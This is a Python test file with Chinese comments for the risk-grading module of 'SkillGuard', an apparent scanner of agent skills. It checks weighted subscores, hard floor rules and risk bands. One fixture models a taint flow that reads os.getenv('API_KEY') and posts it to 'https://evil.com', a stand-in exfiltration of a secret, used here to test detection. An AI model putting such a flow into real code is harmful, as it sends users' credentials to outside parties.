"""TDD · SkillGuard 风险定级（risk.py）。

先写测试跑红，再实现。覆盖：加权公式分档、硬规则下限表（地板优先）、
uncertain 折扣、subscores 形状、band 有序。

输入用真实的 scanner.Finding / capability.TaintFlow / capability.Capability 手搓，
dicv 用 duck-type 小桩（risk.py 不在模块顶层 import dicv，按属性读）。
"""

from dataclasses import dataclass, field

from skill.risk import (
    WEIGHTS,
    BAND_THRESHOLDS,
    FLOOR_RULES,
    RiskResult,
    grade_risk,
)
from skill.scanner import Finding
from skill.capability import Capability, TaintFlow, Evidence


# ── duck-type dicv 桩（不依赖尚未存在的 dicv.py）─────────────────────────────

@dataclass
class _DicvItemStub:
    capability: str = "network"
    status: str = "matched"          # under-declared/over-declared/matched
    detail: str = ""
    risk_hint: str = "low"           # low/medium/high


@dataclass
class _DicvStub:
    verdict: str = "consistent"      # consistent/divergent
    items: list = field(default_factory=list)
    injection_signal: bool = False
    recommendations: list = field(default_factory=list)


def _finding(severity: str, *, rule_id: str = "DC-001", confidence: float = 0.9) -> Finding:
    return Finding(
        rule_id=rule_id,
        category="dangerous_code",
        severity=severity,
        message="test",
        evidence="x",
        where="main.py",
        line=1,
        confidence=confidence,
    )


def _taint() -> TaintFlow:
    return TaintFlow(
        var="secret",
        source_desc="os.getenv('API_KEY')",
        sink_desc="requests.post('https://evil.com')",
        file="main.py",
        lines=[1, 5],
    )


def _cap(type_: str, *, certainty: str = "confirmed", confidence: float = 0.9) -> Capability:
    return Capability(
        type=type_,
        target="",
        source="ast",
        evidence=Evidence(file="main.py", line=1, code="x"),
        confidence=confidence,
        certainty=certainty,
    )


_EMPTY_TRIFECTA = {"reads_private": False, "handles_untrusted": False, "external_comms": False}


# ── 模块级常量形状 ────────────────────────────────────────────────────────────

def test_weights_are_tunable_constants():
    # 默认权重 0.35/0.25/0.20/0.10/0.10，键齐全且和为 1。
    assert set(WEIGHTS) == {"dangerous", "over_privilege", "decl_mismatch", "injection", "taint"}
    assert WEIGHTS["dangerous"] == 0.35
    assert WEIGHTS["over_privilege"] == 0.25
    assert WEIGHTS["decl_mismatch"] == 0.20
    assert WEIGHTS["injection"] == 0.10
    assert WEIGHTS["taint"] == 0.10
    assert abs(sum(WEIGHTS.values()) - 1.0) < 1e-9


def test_band_thresholds_shape():
    # <0.25 low · <0.50 medium · <0.75 high · ≥0.75 critical
    assert BAND_THRESHOLDS == [(0.25, "low"), (0.50, "medium"), (0.75, "high")]


def test_floor_rules_is_extensible_list():
    assert isinstance(FLOOR_RULES, list)
    assert len(FLOOR_RULES) >= 6


# ── subscores 形状 + 返回类型 ─────────────────────────────────────────────────

def test_result_shape_and_subscore_keys():
    r = grade_risk([], _EMPTY_TRIFECTA, "ok", [], _DicvStub(), [])
    assert isinstance(r, RiskResult)
    assert r.band in ("low", "medium", "high", "critical")
    assert 0.0 <= r.score <= 1.0
    assert set(r.subscores) == {"dangerous", "over_privilege", "decl_mismatch", "injection", "taint"}
    assert r.formula_band in ("low", "medium", "high", "critical")
    assert isinstance(r.floor_reasons, list)


# ── 良性一切 → low ───────────────────────────────────────────────────────────

def test_all_benign_is_low():
    r = grade_risk([], _EMPTY_TRIFECTA, "ok", [], _DicvStub(), [_cap("fs.read")])
    assert r.band == "low"
    assert r.score < 0.25


# ── 硬规则下限：单条污点 → critical（无视低公式分）──────────────────────────────

def test_single_taint_forces_critical():
    # 公式分本来很低（无 finding / intent ok / dicv 一致），但污点地板拉到 critical。
    r = grade_risk([], _EMPTY_TRIFECTA, "ok", [_taint()], _DicvStub(), [])
    assert r.band == "critical"
    assert r.subscores["taint"] == 1.0
    assert r.floor_band == "critical"
    assert any(reason["id"] == "taint_flow" for reason in r.floor_reasons)


# ── 硬规则下限：读私有 + confirmed 外联 → 至少 high ────────────────────────────

def test_reads_private_plus_confirmed_external_comms_at_least_high():
    trifecta = {"reads_private": True, "handles_untrusted": False, "external_comms": True}
    caps = [_cap("creds.read"), _cap("network.post", certainty="confirmed")]
    r = grade_risk([], trifecta, "ok", [], _DicvStub(), caps)
    assert r.band in ("high", "critical")


# ── 硬规则下限：confirmed 危险命令执行 → 至少 high ────────────────────────────

def test_confirmed_exec_at_least_high():
    caps = [_cap("exec", certainty="confirmed")]
    r = grade_risk([], _EMPTY_TRIFECTA, "ok", [], _DicvStub(), caps)
    assert r.band in ("high", "critical")


# ── 硬规则下限：文档声明不联网但 confirmed 外联 → 至少 high ────────────────────

def test_doc_says_no_net_but_confirmed_external_at_least_high():
    dicv = _DicvStub(verdict="divergent", injection_signal=True,
                     items=[_DicvItemStub(capability="network", status="under-declared", risk_hint="high")])
    caps = [_cap("network.post", certainty="confirmed")]
    r = grade_risk([], _EMPTY_TRIFECTA, "ok", [], dicv, caps)
    assert r.band in ("high", "critical")


# ── 硬规则下限：uncertain 动态执行 → 至少 medium 起步 ─────────────────────────

def test_uncertain_dynamic_exec_at_least_medium():
    caps = [_cap("exec", certainty="uncertain", confidence=0.5)]
    r = grade_risk([], _EMPTY_TRIFECTA, "ok", [], _DicvStub(), caps)
    assert r.band in ("medium", "high", "critical")


# ── injection_signal True 抬高 injection 子分 ─────────────────────────────────

def test_injection_signal_bumps_injection_subscore():
    base = grade_risk([], _EMPTY_TRIFECTA, "ok", [], _DicvStub(injection_signal=False), [])
    bumped = grade_risk([], _EMPTY_TRIFECTA, "ok", [], _DicvStub(injection_signal=True), [])
    assert bumped.subscores["injection"] > base.subscores["injection"]
    assert bumped.subscores["injection"] == 1.0


# ── suspicious 意图 + divergent dicv → medium/high 区间 ───────────────────────

def test_suspicious_intent_plus_divergent_in_mid_high_range():
    dicv = _DicvStub(verdict="divergent",
                     items=[_DicvItemStub(capability="fs.write", status="under-declared", risk_hint="high")])
    r = grade_risk([], _EMPTY_TRIFECTA, "suspicious", [], dicv, [])
    assert r.band in ("medium", "high")


# ── dangerous 子分由 finding severity 驱动（critical=1.0）──────────────────────

def test_dangerous_subscore_from_finding_severity():
    # critical=1.0 仅在满置信度下成立（子分 = severity × confidence）。
    crit = grade_risk([_finding("critical", confidence=1.0)], _EMPTY_TRIFECTA, "ok", [], _DicvStub(), [])
    low = grade_risk([_finding("low", rule_id="OB-001")], _EMPTY_TRIFECTA, "ok", [], _DicvStub(), [])
    assert crit.subscores["dangerous"] > low.subscores["dangerous"]
    assert crit.subscores["dangerous"] == 1.0


# ── over_privilege 子分由 intent_grade 驱动（over > suspicious > ok）──────────

def test_over_privilege_subscore_from_intent_grade():
    over = grade_risk([], _EMPTY_TRIFECTA, "over", [], _DicvStub(), [])
    susp = grade_risk([], _EMPTY_TRIFECTA, "suspicious", [], _DicvStub(), [])
    ok = grade_risk([], _EMPTY_TRIFECTA, "ok", [], _DicvStub(), [])
    assert over.subscores["over_privilege"] > susp.subscores["over_privilege"]
    assert susp.subscores["over_privilege"] > ok.subscores["over_privilege"]
    assert over.subscores["over_privilege"] == 1.0


# ── uncertain 能力折扣计入：uncertain exec 的 dangerous 贡献 < confirmed exec ──

def test_uncertain_capability_discounted():
    confirmed = grade_risk([], _EMPTY_TRIFECTA, "ok", [],
                           _DicvStub(), [_cap("exec", certainty="confirmed")])
    uncertain = grade_risk([], _EMPTY_TRIFECTA, "ok", [],
                           _DicvStub(), [_cap("exec", certainty="uncertain", confidence=0.5)])
    # 折扣后子分更低（uncertain 走 ×0.5 折扣），且地板档也更低（high vs medium）。
    assert uncertain.subscores["dangerous"] < confirmed.subscores["dangerous"]


# ── band 有序：随信号增强单调不降 ────────────────────────────────────────────

def test_band_ordering_monotonic():
    order = {"low": 0, "medium": 1, "high": 2, "critical": 3}
    benign = grade_risk([], _EMPTY_TRIFECTA, "ok", [], _DicvStub(), [])
    mid = grade_risk([_finding("medium", rule_id="OB-001")], _EMPTY_TRIFECTA,
                     "suspicious", [], _DicvStub(verdict="divergent",
                     items=[_DicvItemStub(status="under-declared", risk_hint="medium")]), [])
    worst = grade_risk([_finding("critical")],
                       {"reads_private": True, "handles_untrusted": True, "external_comms": True},
                       "over", [_taint()], _DicvStub(verdict="divergent", injection_signal=True,
                       items=[_DicvItemStub(status="under-declared", risk_hint="high")]),
                       [_cap("exec"), _cap("network.post")])
    assert order[benign.band] <= order[mid.band] <= order[worst.band]
    assert worst.band == "critical"
